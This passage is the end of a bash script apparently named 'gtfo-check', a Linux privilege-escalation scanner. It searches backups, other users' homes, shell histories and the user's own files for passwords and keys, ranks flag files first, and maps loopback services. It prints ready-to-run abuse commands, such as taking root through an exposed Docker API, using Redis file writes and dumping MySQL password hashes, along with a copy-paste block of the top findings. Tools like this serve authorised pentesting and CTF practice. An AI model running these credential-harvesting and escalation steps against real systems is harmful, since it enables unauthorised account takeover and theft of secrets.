          printf '%s\n' "$_bf"
      done | head -20)
if [ -n "$BACKUPS" ]; then
    DETAIL=""
    while IFS= read -r bf; do
        [ -n "$bf" ] || continue
        DETAIL="${DETAIL}  $bf  [$(ls -lh "$bf" 2>/dev/null | awk '{print $5}')]  $(file -b "$bf" 2>/dev/null | cut -c1-45)
"
    done <<< "$BACKUPS"
    BK_N=0
    while IFS= read -r bf; do
        [ -n "$bf" ] && [ "$BK_N" -lt 5 ] || continue
        bnames=""
        case "$(file -b "$bf" 2>/dev/null)" in
            *tar*|*gzip*|*bzip2*|*XZ*) bnames=$(timeout 6 tar tf "$bf" 2>/dev/null) ;;
            *Zip*) bnames=$(timeout 6 unzip -Z1 "$bf" 2>/dev/null) ;;
            *text*|*script*)
                bh=$(grep -inE "$CRED_RE" "$bf" 2>/dev/null | grep -vEi "$NOISE_RE" \
                    | grep -vE "[=:][[:space:]]*[\"']?[^A-Za-z0-9]{0,4}[\"']?[[:space:];,]*\$|:\\*:|^[0-9]+:[[:space:]]*[-*+] " | head -3 | cut -c1-170)
                if [ -n "$bh" ]; then
                    BK_N=$((BK_N + 1))
                    add_finding HIGH "Credentials in backup file $bf" "$(printf '%s\n' "$bh" | sed 's/^/  /')
$(reuse_hint)" "cat $bf"
                fi
                continue ;;
        esac
        bsens=$(printf '%s\n' "$bnames" | grep -E '(^|/)(id_(rsa|ed25519|ecdsa|dsa)[^/]*|\.ssh/.*|shadow[^/]*|\.bash_history|\.env[^/]*|wp-config\.php|\.git-credentials|\.pgpass|\.my\.cnf|[^/]*\.kdbx|authorized_keys|credentials[^/]*|secrets?\.[^/]*|[^/]*\.pem|[^/]*\.key|sudoers)$' | head -8)
        [ -n "$bsens" ] || continue
        BK_N=$((BK_N + 1))
        add_finding HIGH "Backup archive with sensitive files inside: $bf" \
            "$(ls -l "$bf" 2>/dev/null)
contains:
$(printf '%s\n' "$bsens" | sed 's/^/  /')
A readable archive hands over files you could not read in place (keys, hashes, history, configs)." \
            "tar tf $bf 2>/dev/null || unzip -l $bf"
    done <<< "$BACKUPS"
    FIRST=$(echo "$BACKUPS" | head -1)
    add_finding MED "Readable backup files / archives" \
        "$(printf '%s' "$DETAIL" | sed 's/^  //' | cap_list 10)" \
        "# look before unpacking:
$(case "$(file -b "$FIRST" 2>/dev/null)" in
    *text*|*script*|*JSON*|*XML*) printf "grep -niE 'passw|secret|token|key' %s | head -20" "$FIRST" ;;
    *Zip*)   printf 'unzip -l %s' "$FIRST" ;;
    *gzip*|*bzip2*|*XZ*|*tar*) case "$FIRST" in
                 *.tar*|*.tgz|*.tbz*) printf 'tar tf %s | head -40' "$FIRST" ;;
                 *) printf 'zcat %s 2>/dev/null | head -40   # or: tar tf %s' "$FIRST" "$FIRST" ;;
             esac ;;
    *SQLite*) printf 'sqlite3 %s .tables' "$FIRST" ;;
    *)       printf 'file %s' "$FIRST" ;;
esac)"
fi

# Other users' files you can read: group them per home, interesting first,
# and look inside the small text ones instead of only naming them.
OTHER_HOME=$(timeout 15 find /home /root -xdev -readable -not -user "$ME" -type f \
    -not -path "$HOME/*" -not -path "*/snap/*" -not -path "*/.cache/*" -not -path "*/.local/lib/*" \
    -not -path "*/.git/*" -not -path "*/node_modules/*" -not -name "*.sample" -not -path "*/.npm/*" \
    -not -path "*/site-packages/*" -not -path "*/.cargo/*" -not -path "*/.rustup/*" -not -path "*/go/pkg/*" \
    2>/dev/null | head -400)
if [ -n "$OTHER_HOME" ]; then
    OH_RANKED=$(printf '%s\n' "$OTHER_HOME" | awk '{
        s = 5; f = $0; n = split(f, a, "/"); b = a[n]
        if (b ~ /^(user|root|flag)\.txt$/) s = 0
        else if (b ~ /(history|_history)$|^\.viminfo$|^\.lesshst$|^\.python_history$/) s = 1
        else if (b ~ /^id_|\.pem$|\.key$|\.kdbx$|\.ovpn$|\.gpg$|authorized_keys|\.git-credentials|\.netrc|\.pgpass|\.my\.cnf|\.env|credentials|secret|passw|token/) s = 1
        else if (b ~ /\.(txt|md|log|sql|csv|json|ya?ml|xml|conf|cfg|ini|sh|py|php|js|rb|pl|bak|old|zip|tar|gz|db|sqlite|doc|docx|xls|xlsx|pdf|wav|mp3|png|jpg|pcap|pcapng)$/) s = 2
        else if (b !~ /^\./) s = 3
        else if (b ~ /^\.(bashrc|profile|bash_logout|zshrc|bash_profile)$/) s = 9
        print s "\t" f }' | sort -n -k1,1 -s | cut -f2-)
    add_finding MED "Readable files in other users' home dirs" \
        "$(printf '%s\n' "$OH_RANKED" | cap_list 18)
Ordered by how likely they matter: flags and histories, keys and credential files, notes and
documents, then the rest. Shell start-up files come last." \
        "ls -laR $(printf '%s\n' "$OH_RANKED" | head -1 | awk -F/ '{print "/" $2 "/" $3}') 2>/dev/null | head -60"
    OH_N=0
    while IFS= read -r of; do
        [ -n "$of" ] && [ "$OH_N" -lt 6 ] || continue
        case "$of" in *.bashrc|*.profile|*.bash_logout|*.zshrc) continue ;; esac
        [ "$(stat -c %s "$of" 2>/dev/null || echo 999999999)" -lt 300000 ] 2>/dev/null || continue
        grep -Iq . "$of" 2>/dev/null || continue
        case "$of" in
            *history|*.viminfo|*.lesshst)
                oh=$(grep -nE '(^|[[:space:]])(sudo|su|ssh|sshpass|mysql|psql|mongo|redis-cli|curl|wget|ftp|scp|rsync|openssl|htpasswd|useradd|chpasswd|passwd|export|echo|zip|7z|gpg|docker|kubectl|git clone|ansible)[[:space:]]' "$of" 2>/dev/null | head -8 | cut -c1-170)
                [ -n "$oh" ] || continue
                OH_N=$((OH_N + 1))
                add_finding HIGH "Readable shell history of another user: $of" \
                    "$(printf '%s\n' "$oh" | sed 's/^/  /')
Commands another user typed: passwords on command lines, hosts they log in to, how jobs are run." "cat $of"
                continue ;;
        esac
        printf '%s\n' "$CRED_FILES" | grep -qxF -- "$of" && continue
        # a short note, hidden file or "backup" of another user: show it, a password
        # often stands on a line of its own with nothing a pattern can hold on to
        ofb=${of##*/}
        if [ "$(wc -l < "$of" 2>/dev/null || echo 99)" -le 12 ] && [ "$(stat -c %s "$of" 2>/dev/null || echo 99999)" -le 1500 ]; then
            case "$ofb" in
                .bash*|.profile|.zsh*|.selected_editor|.sudo_as_admin*|.hushlogin|.lesshst|.wget-hsts|.Xauthority|.ICEauthority|.dmrc|.xsession*|user.txt|root.txt|flag.txt) ;;
                .*|*backup*|*bak|*old|*note*|*pass*|*pw*|*cred*|*secret*|*todo*|*key*|*login*|*.txt)
                    ohsev=MED
                    if grep -qiE 'pass|pw|pwd|secret|key|cred|login|backup|steg|token' "$of" 2>/dev/null || printf '%s' "$ofb" | grep -qiE 'backup|bak|pass|pw|cred|secret|key|login'; then ohsev=HIGH; fi
                    OH_N=$((OH_N + 1))
                    add_finding "$ohsev" "Short note in another user's home: $of" \
                        "$(ls -l "$of" 2>/dev/null)
$(head -12 "$of" 2>/dev/null | cut -c1-170 | sed 's/^/  /')
A line with a single odd word is probably a password; the text around it says what it is for
(an account, an archive, a file hidden in a picture).
$(reuse_hint)" "cat $of"
                    continue ;;
            esac
        fi
        case "$of" in *.py|*.sh|*.js|*.php|*.rb|*.pl|*.go|*.java|*.ts|*.sage|*.c) ohre="$CODE_CRED_RE" ;; *) ohre="$CRED_RE" ;; esac
        oh=$(grep -inE "$ohre" "$of" 2>/dev/null | grep -vEi "$NOISE_RE" | head -4 | cut -c1-170)
        [ -n "$oh" ] || continue
        OH_N=$((OH_N + 1))
        add_finding HIGH "Credentials in another user's file: $of" \
            "$(printf '%s\n' "$oh" | sed 's/^/  /')
$(reuse_hint)" "cat $of"
    done <<< "$OH_RANKED"
fi
# your own home: notes, dotfiles and app data are where earlier passwords sit
if [ "$IS_ROOT" -eq 0 ] && [ -d "$HOME" ]; then
    OWN_N=0
    while IFS= read -r of; do
        [ -n "$of" ] && [ "$OWN_N" -lt 5 ] || continue
        case "$CRED_FILES" in *"$of"*) continue ;; esac
        printf '%s' "$of" | grep -qEi '/(changes|changelog|news|history|readme|licen[sc]e|copying|authors|todo)[^/]*$' && continue
        grep -Iq . "$of" 2>/dev/null || continue
        case "$of" in *.py|*.sh|*.js|*.php|*.rb|*.pl) ore="$CODE_CRED_RE" ;; *) ore="$CRED_RE" ;; esac
        oh=$(grep -inE "$ore" "$of" 2>/dev/null | grep -vEi "$NOISE_RE" \
            | grep -vE "[=:][[:space:]]*[\"']?[^A-Za-z0-9]{0,4}[\"']?[[:space:];,]*\$|:\\*:" | head -4 | cut -c1-170)
        [ -n "$oh" ] || continue
        OWN_N=$((OWN_N + 1))
        add_finding HIGH "Credentials in a file in your own home: $of" \
            "$(printf '%s\n' "$oh" | sed 's/^/  /')
$(reuse_hint)" "cat $of"
    done < <(timeout 10 find "$HOME" -maxdepth 5 -xdev -type f -readable -size +0 -size -300k \
        ! -path '*/.cache/*' ! -path '*/node_modules/*' ! -path '*/.git/*' ! -path '*/.local/lib/*' ! -path '*/site-packages/*' \
        ! -path '*/.npm/*' ! -path '*/.cargo/*' ! -path '*/.rustup/*' ! -name '.bashrc' ! -name '.profile' ! -name '.bash_logout' \
        ! -name '*history' -printf '%T@ %p\n' 2>/dev/null | sort -rn | cut -d' ' -f2- | head -120)
fi
OPT_DIRS=""
for ndd in /opt /srv; do
    [ -d "$ndd" ] || continue
    for subdir in "$ndd"/*/ "$ndd"/.[!.]*/; do
        [ -d "$subdir" ] || continue
        [ -n "$(ls -A "$subdir" 2>/dev/null)" ] || continue
        sd=${subdir%/}
        # unusual first: yours to write, not root's, hidden, or changed recently
        orank=5
        [ -n "$(find "$sd" -maxdepth 0 -mtime -30 2>/dev/null)" ] && orank=3
        case "${sd##*/}" in .*) orank=2 ;; esac
        [ -O "$sd" ] || [ -n "$(find "$sd" -maxdepth 0 ! -user root 2>/dev/null)" ] && orank=1
        [ -w "$sd" ] && orank=0
        OPT_DIRS="${OPT_DIRS}$orank	$sd  ($(ls -ld "$sd" 2>/dev/null | awk '{print $1, $3":"$4}'))$([ -w "$sd" ] && printf '  <- writable by you')
"
    done
done
[ -n "$OPT_DIRS" ] && add_finding INFO "Non-default directories in /opt, /srv" \
    "$(printf '%s' "$OPT_DIRS" | sort -n -k1,1 -s | cut -f2- | cap_list 12)
Applications installed by hand live here. Writable, non-root-owned, hidden and recently
changed ones are listed first." \
    "ls -la /opt /srv 2>/dev/null"

# ======================= INTERNAL SERVICES =========================
# Who listens, and as whom. The kernel table gives the owning uid, which
# matters more than the port number: an unknown service owned by root is a
# bigger lead than a known one owned by nobody.
port_name() {
    case "$1" in
        3306) printf 'MySQL/MariaDB' ;; 5432) printf 'PostgreSQL' ;; 6379) printf 'Redis' ;; 27017) printf 'MongoDB' ;;
        11211) printf 'Memcached' ;; 9200) printf 'Elasticsearch' ;; 5984) printf 'CouchDB' ;; 8086) printf 'InfluxDB' ;;
        7474) printf 'Neo4j' ;; 2375|2376) printf 'Docker API' ;; 9222) printf 'Chrome DevTools debugger' ;;
        9229) printf 'Node.js inspector' ;; 5005|8000) printf 'debug/dev HTTP' ;; 2379|2380) printf 'etcd' ;;
        8500|8501) printf 'Consul' ;; 8200) printf 'Vault' ;; 2181) printf 'ZooKeeper' ;; 19999) printf 'Netdata' ;;
        631) printf 'CUPS' ;; 25|587) printf 'SMTP' ;; 53) printf 'DNS' ;; 22) printf 'SSH' ;; 873) printf 'rsync' ;;
        5900|5901|5902) printf 'VNC' ;; 5672) printf 'AMQP' ;; 15672) printf 'RabbitMQ management' ;; 1883) printf 'MQTT' ;;
        7687) printf 'Neo4j Bolt' ;; 10250) printf 'kubelet API' ;; 10255) printf 'kubelet read-only API' ;; 6443) printf 'Kubernetes API' ;;
        8065) printf 'Mattermost' ;; 8009) printf 'Tomcat AJP' ;; 3128) printf 'Squid proxy' ;; 1433) printf 'MSSQL' ;; 8089) printf 'Splunk management' ;;
        8983) printf 'Solr' ;; 10000) printf 'Webmin' ;; 4369) printf 'Erlang epmd' ;; 389|636) printf 'LDAP' ;;
        21) printf 'FTP' ;; 23) printf 'Telnet' ;; 111) printf 'rpcbind' ;; 2049) printf 'NFS' ;; 139|445) printf 'SMB' ;;
        161) printf 'SNMP' ;; 3389) printf 'RDP' ;; 6000|6001) printf 'X11' ;; 9000) printf 'PHP-FPM or HTTP' ;;
        80|443|3000|5000|8080|8081|8088|8443|8888|9090|9091|8001|8008|8090|4000|4200|5601|7000|7001|8161|9443) printf 'HTTP' ;;
        *) return 1 ;;
    esac
}
LISTEN=$( { awk '$4=="0A" {print $2, $8}' /proc/net/tcp 2>/dev/null
            awk '$4=="0A" {print $2, $8}' /proc/net/tcp6 2>/dev/null; } | while read -r la luid; do
    lip=${la%:*}; lport=$((16#${la##*:}))
    case "$lip" in
        0100007F|00000000000000000000000001000000|0000000000000000FFFF00000100007F) lscope=lo ;;
        *) lscope=any ;;
    esac
    printf '%s %s %s\n' "$lport" "$luid" "$lscope"
done | sort -un -k1,1)
if [ -z "$LISTEN" ]; then
    # no kernel table: fall back to ss / netstat, owner unknown
    LISTEN=$( { ss -tln 2>/dev/null | tail -n +2 | awk '{print $4}'; netstat -tln 2>/dev/null | awk '/^tcp/ {print $4}'; } \
        | awk '{ n = split($0, a, ":"); p = a[n]; s = ($0 ~ /^(127\.|\[::1\]|localhost|::1)/) ? "lo" : "any"; if (p ~ /^[0-9]+$/) print p, "?", s }' | sort -un -k1,1)
fi
PS_LISTEN=$(ps -eo user=,args= 2>/dev/null | grep -vE '^[^ ]+ +\[|gtfo-check' | cut -c1-200)
PORT_N=0
PORT_REST=""
PORT_PUBLIC=""
while read -r port puid pscope; do
    [ -n "$port" ] || continue
    pown=$(awk -F: -v u="$puid" '$3==u {print $1; exit}' /etc/passwd 2>/dev/null); [ -n "$pown" ] || pown="uid $puid"
    pname=$(port_name "$port") || pname=""
    pproc=$(printf '%s\n' "$PS_LISTEN" | grep -E "(^|[^0-9.])$port([^0-9]|\$)" | head -1 | cut -c1-150)
    if [ "$pscope" != lo ]; then
        PORT_PUBLIC="${PORT_PUBLIC}$port  ${pname:-unknown}  owner: $pown${pproc:+  ($pproc)}
"
        continue
    fi
    case "$port" in 22|53) continue ;; esac
    pline="owner: $pown${pproc:+
process: $pproc}"
    phttp=0
    case "$pname" in *HTTP*) phttp=1 ;; esac
    printf '%s\n' "$pproc" | grep -qiE 'http|gunicorn|uvicorn|flask|node|php -S|nginx|apache|java|ruby|rails|django|werkzeug' && phttp=1
    if [ "$phttp" -eq 1 ]; then
        phint="curl -si http://127.0.0.1:$port/ | head -30"
    else
        phint="nc -nv 127.0.0.1 $port   # see what answers"
    fi
    phint="$phint
# to reach it from your own machine:
ssh -L $port:127.0.0.1:$port <user>@<this-host>"
    psev=INFO
    [ "$puid" = 0 ] && psev=MED
    pwhy="Only reachable from the box itself. Services behind loopback are often left without
authentication or unpatched because nobody outside can reach them."
    case "$port" in
        3306) psev=MED; pwhy="Internal database. Use credentials found in configs or process arguments; try the
application's own account before root."; phint="mysql -h 127.0.0.1 -P 3306 -u <user> -p
mysql -h 127.0.0.1 -u <user> -p -e 'select user,host,authentication_string from mysql.user;'" ;;
        5432) psev=MED; pwhy="Internal database. Use credentials found in configs or process arguments."; phint="psql -h 127.0.0.1 -U <user> -W" ;;
        6379) psev=HIGH; pwhy="Redis can write files as the account it runs as. $(if grep -qsE '^[[:space:]]*requirepass[[:space:]]' /etc/redis/*.conf 2>/dev/null; then printf 'requirepass is set in the readable config, so the password is there.'; else printf 'It is often left without a password.'; fi)"; phint="redis-cli -h 127.0.0.1 INFO
redis-cli -h 127.0.0.1 CONFIG GET dir" ;;
        27017) psev=MED; pwhy="Internal database, often without authentication."; phint="mongosh 127.0.0.1:27017 --eval 'db.adminCommand({listDatabases:1})' 2>/dev/null || mongo 127.0.0.1:27017" ;;
        11211) psev=MED; phint="printf 'stats\r\n' | nc 127.0.0.1 11211" ;;
        9200) psev=MED; phint="curl -s http://127.0.0.1:9200/_cat/indices" ;;
        2375|2376) psev=CRIT; pwhy="The Docker API without TLS client auth is the same as the docker socket: root on the host."; phint="curl -s http://127.0.0.1:$port/version
docker -H tcp://127.0.0.1:$port ps" ;;
        9222|9229|5005) psev=HIGH; pwhy="A debugger port: whoever connects runs code as the owner of the process ($pown)."; phint="curl -s http://127.0.0.1:$port/json 2>/dev/null | head -20" ;;
        2379|8500|8200|2181) psev=MED; pwhy="Configuration/secret store. Often readable without authentication from loopback." ;;
        631) psev=INFO; pwhy="CUPS web interface. The scheduler runs as root; members of lpadmin can reconfigure it." ;;
        25|587) psev=INFO ;;
    esac
    [ "$puid" = 0 ] && [ "$psev" = INFO ] && case "$port" in 25|587|631) ;; *) psev=MED ;; esac
    if [ "$PORT_N" -ge 12 ]; then
        PORT_REST="${PORT_REST}$port  ${pname:-unknown}  owner: $pown
"
        continue
    fi
    PORT_N=$((PORT_N + 1))
    ptitle="${pname:-Unidentified service}"
    [ -n "$pproc" ] && [ -n "$pname" ] && case "$port" in 3306|5432|6379|27017|11211|22|25|631) ;; *) ptitle="$pname (guessed from the port number)" ;; esac
    add_finding "$psev" "$ptitle on 127.0.0.1:$port, running as $pown" \
        "$pline
$pwhy" "$phint"
done <<< "$LISTEN"
[ -n "$PORT_REST" ] && add_finding INFO "More loopback-only listeners" "$(printf '%s' "$PORT_REST" | cap_list 15)" ""
if [ -n "$PORT_PUBLIC" ]; then
    add_finding INFO "Services listening on all interfaces (owner and process)" \
        "$(printf '%s' "$PORT_PUBLIC" | cap_list 15)
Reachable from outside too. Listed for the owner: a network service running as root or as
another user is a way to that account if it has a flaw or weak credentials." ""
fi

# ======================= RECENTLY MODIFIED =========================
RECENT=$(timeout 20 find /opt /srv /home /var/www /usr/local /tmp -mmin -4320 -type f \
    -not -path "*/.cache/*" -not -path "*/.git/*" -not -path "*/node_modules/*" \
    -not -path '/tmp/gtfo.*' -not -name '.X*-lock' -not -name "$SELF_NAME" -not -name '*.pid' 2>/dev/null | head -15)
[ -n "$RECENT" ] && add_finding INFO "Recently modified files (last 3 days)" \
    "$(echo "$RECENT" | cap_list 10)" ""

# ============================= REPORT ==============================
TOTAL=$(wc -l < "$FINDINGS" 2>/dev/null | tr -d ' ')
[ -z "$TOTAL" ] && TOTAL=0

echo ""
echo -e "${BOLD}${CYAN}╔══════════════════════════════════════════════════════╗${NC}"
echo -e "${BOLD}${CYAN}║  gtfo-check — privilege escalation report            ║${NC}"
echo -e "${BOLD}${CYAN}╚══════════════════════════════════════════════════════╝${NC}"
echo -e "  user: ${BOLD}${ME}${NC}   host: $(hostname 2>/dev/null)   findings: ${BOLD}${TOTAL}${NC}"
[ "$IS_ROOT" -eq 1 ] && echo -e "  ${YELLOW}already uid 0 — writable-path checks skipped, looting only${NC}"

if [ "$TOTAL" -eq 0 ]; then
    echo ""
    echo -e "  ${YELLOW}No privilege escalation vectors found.${NC}"
    echo -e "  Try: ${CYAN}-v${NC} for recon context, or check kernel exploits manually."
    echo ""
    exit 0
fi

LAST_SEV=""
IDX=0
while IFS='|' read -r n sev t64 d64 c64; do
    [ -z "$sev" ] && continue
    title=$(_unb64 "$t64"); detail=$(_unb64 "$d64"); cmds=$(_unb64 "$c64")
    if [ "$sev" != "$LAST_SEV" ]; then
        case "$sev" in
            CRIT) header "${RED}CRITICAL — instant root${NC}" ;;
            HIGH) header "${YELLOW}HIGH — likely root with one more step${NC}" ;;
            MED)  header "${CYAN}MEDIUM — lateral movement / credential access${NC}" ;;
            INFO) header "INFO — context worth a look" ;;
        esac
        LAST_SEV="$sev"
    fi
    IDX=$((IDX+1))
    case "$sev" in
        CRIT) MARK="${RED}✗${NC}" ;;
        HIGH) MARK="${YELLOW}✗${NC}" ;;
        *)    MARK="${GREEN}✓${NC}" ;;
    esac
    echo ""
    # %b for color vars (they hold literal \033), %s for content so that
    # backslashes in commands survive verbatim.
    printf '  %b %b[%s] %s%b\n' "$MARK" "$BOLD" "$IDX" "$title" "$NC"
    [ -n "$detail" ] && printf '%s\n' "$detail" | while IFS= read -r dl; do
        printf '    %b%s%b\n' "$CYAN" "$dl" "$NC"
    done
    if [ -n "$cmds" ]; then
        printf '%s\n' "$cmds" | while IFS= read -r cl; do
            printf '      %b$ %s%b\n' "$GREEN" "$cl" "$NC"
        done
    fi
done < <(sort -t'|' -k1,1n -k3,3 "$FINDINGS")

# ---------------- copy-paste block: commands only ----------------
HAS_CMDS=$(while IFS='|' read -r n sev t64 d64 c64; do
    [ "$n" -le 1 ] && [ -n "$(_unb64 "$c64")" ] && { echo x; break; }
done < "$FINDINGS")

if [ -n "$HAS_CMDS" ]; then
    echo ""
    echo -e "${BOLD}${CYAN}━━━ COPY-PASTE (CRITICAL and HIGH only) ━━━━━━━━━━━━━━━${NC}"
    echo ""
    IDX=0
    while IFS='|' read -r n sev t64 d64 c64; do
        cmds=$(_unb64 "$c64")
        [ -n "$cmds" ] || continue
        [ "$n" -le 1 ] || continue     # the rest have their commands next to the finding
        IDX=$((IDX+1))
        printf '# [%s] %s\n' "$sev" "$(_unb64 "$t64")"
        printf '%s\n\n' "$cmds"
    done < <(sort -t'|' -k1,1n "$FINDINGS")
fi

# ============================== RECON ==============================
if [ "$VERBOSE" -eq 1 ]; then
    header "RECON (verbose)"
    echo -e "  ${BOLD}Kernel:${NC} $(uname -a 2>/dev/null)"
    echo -e "  ${BOLD}Distro:${NC} $(grep -h PRETTY_NAME /etc/*release 2>/dev/null | head -1 | cut -d= -f2- | tr -d '"')"
    echo -e "  ${BOLD}id:${NC} $(id 2>/dev/null)"

    echo -e "\n  ${BOLD}All listening sockets:${NC}"
    (ss -tulnp 2>/dev/null || netstat -tulnp 2>/dev/null) | sed 's/^/    /'

    if [ -n "$CAP_OUTPUT" ]; then
        echo -e "\n  ${BOLD}All capabilities:${NC}"
        echo "$CAP_OUTPUT" | sed 's/^/    /'
    fi

    echo -e "\n  ${BOLD}Root processes:${NC}"
    ps aux 2>/dev/null | awk '$1=="root"' \
        | grep -vE '\[.*\]|/sbin/init|systemd$|systemd-|/lib/systemd' | head -15 | sed 's/^/    /'

    echo -e "\n  ${BOLD}Mounts without nosuid:${NC}"
    mount 2>/dev/null | grep -vE 'proc|sysfs|devpts|tmpfs|cgroup|securityfs|debugfs|mqueue|hugetlb|pstore|bpf|fusectl|configfs|devtmpfs|tracefs' \
        | grep -v nosuid | sed 's/^/    /'

    echo -e "\n  ${BOLD}SUID inventory (incl. defaults):${NC}"
    echo "$SUID_CACHE" | awk '{print "    "$1"  "$3":"$4"  "$NF}'
fi

# ============================= SUMMARY =============================
C_CRIT=$(cut -d'|' -f2 "$FINDINGS" | grep -c '^CRIT$')
C_HIGH=$(cut -d'|' -f2 "$FINDINGS" | grep -c '^HIGH$')
C_MED=$(cut -d'|' -f2 "$FINDINGS" | grep -c '^MED$')
C_INFO=$(cut -d'|' -f2 "$FINDINGS" | grep -c '^INFO$')

echo ""
echo -e "${BOLD}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
[ "$C_CRIT" -gt 0 ] && echo -e "  ${RED}${BOLD}$C_CRIT CRITICAL${NC}  — start here"
[ "$C_HIGH" -gt 0 ] && echo -e "  ${YELLOW}$C_HIGH HIGH${NC}"
[ "$C_MED"  -gt 0 ] && echo -e "  ${CYAN}$C_MED MEDIUM${NC}"
[ "$C_INFO" -gt 0 ] && echo -e "  $C_INFO INFO"
[ "$VERBOSE" -eq 0 ] && echo -e "  ${CYAN}run with -v for recon context${NC}"
echo -e "  ref: ${CYAN}https://gtfobins.github.io/${NC}"
echo -e "${BOLD}━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━${NC}"
